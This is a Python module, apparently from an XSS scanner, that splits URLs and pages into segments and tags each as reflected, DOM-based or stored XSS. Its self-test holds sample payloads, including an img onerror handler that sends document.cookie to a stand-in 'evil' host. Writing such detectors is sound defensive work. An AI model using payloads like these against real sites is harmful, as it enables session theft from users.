"""
Split a URL and its page into the small pieces where XSS can hide.

Each piece is a dict: {"where": human label, "text": raw code, "xss_type": ...}
  - URL parameters           -> Reflected (attacker puts code in the link)
  - URL fragment after '#'   -> DOM-based (never sent to the server)
  - inline <script> blocks, event handlers (onerror=...), javascript: links,
    srcdoc frames            -> Reflected if the code came from the URL, else Stored

Self-test:  python segments.py
"""
import re

from bs4 import BeautifulSoup

from config import MAX_SEGMENTS
from decoder import try_decode

URL_ATTRS = ("href", "src", "action", "formaction", "data", "xlink:href")
BAD_SCHEMES = ("javascript:", "vbscript:", "data:text/html")
# "do nothing" links that almost every site uses; no code runs, so they are not checked
NO_OP_LINK = re.compile(r"^javascript:\s*(void\s*\(?\s*0\s*\)?|;|//|false|return\s+false)?\s*;?\s*$", re.I)


def url_segments(url):
    """Pieces taken from the address itself, kept exactly as typed (still encoded)."""
    out = []
    base, _, fragment = url.partition("#")
    query = base.partition("?")[2]
    for pair in filter(None, query.split("&")):
        name, _, value = pair.partition("=")
        if value:
            out.append({"where": f'URL parameter "{try_decode(name)}"', "text": value,
                        "xss_type": "Reflected", "origin": "url"})
    if fragment:
        out.append({"where": "URL fragment (#)", "text": fragment, "xss_type": "DOM-based", "origin": "url"})
    return out


def _open_tag(tag):
    attrs = " ".join(f'{k}="{" ".join(v) if isinstance(v, list) else v}"' for k, v in tag.attrs.items())
    return f"<{tag.name} {attrs}>"


def page_segments(html_text, url_values=(), soup=None):
    """Pieces taken from the downloaded HTML (pass `soup` when the page is already parsed)."""
    soup = soup or BeautifulSoup(html_text, "html.parser")
    found = []
    for i, s in enumerate(soup.find_all("script"), 1):
        if not s.get("src") and s.string and s.string.strip():
            found.append((f"Inline <script> #{i}", f"<script>{s.string.strip()}</script>"))
    for tag in soup.find_all(True):
        attrs = {k.lower(): v for k, v in tag.attrs.items()}
        if any(k.startswith("on") for k in attrs):
            found.append((f"<{tag.name}> event handler", _open_tag(tag)))
        for a in URL_ATTRS:
            v = str(attrs.get(a, "")).strip().lower()
            if v.startswith(BAD_SCHEMES) and not NO_OP_LINK.match(v):
                found.append((f"<{tag.name} {a}>", _open_tag(tag)))
        if attrs.get("srcdoc"):
            found.append((f"<{tag.name} srcdoc>", str(attrs["srcdoc"])))

    norm = lambda s: re.sub(r"[\s\"'/]", "", try_decode(s).lower())   # ignore quoting differences
    decoded_url = [norm(v) for v in url_values if len(norm(v)) >= 4]
    out, seen = [], set()
    for where, text in found:
        if text in seen:
            continue
        seen.add(text)
        dec = norm(text)
        reflected = any(v in dec or dec in v for v in decoded_url)
        out.append({"where": where, "text": text, "xss_type": "Reflected" if reflected else "Stored",
                    "origin": "page"})
    return out[:MAX_SEGMENTS]


def all_segments(url, html_text, soup=None):
    from_url = url_segments(url)
    return from_url + page_segments(html_text, [s["text"] for s in from_url], soup)


if __name__ == "__main__":
    page = """<html><body><p>Results for <script>alert(1)</script></p>
              <div class="review">Nice! <img src=x onerror="fetch('//evil?c='+document.cookie)"></div>
              <a href="javascript:alert(2)">click</a><script src="/app.js"></script></body></html>"""
    for s in all_segments("http://site/?q=%3Cscript%3Ealert(1)%3C/script%3E#<b>x</b>", page):
        print(f'{s["xss_type"]:9} | {s["where"]:28} | {s["text"][:60]}')
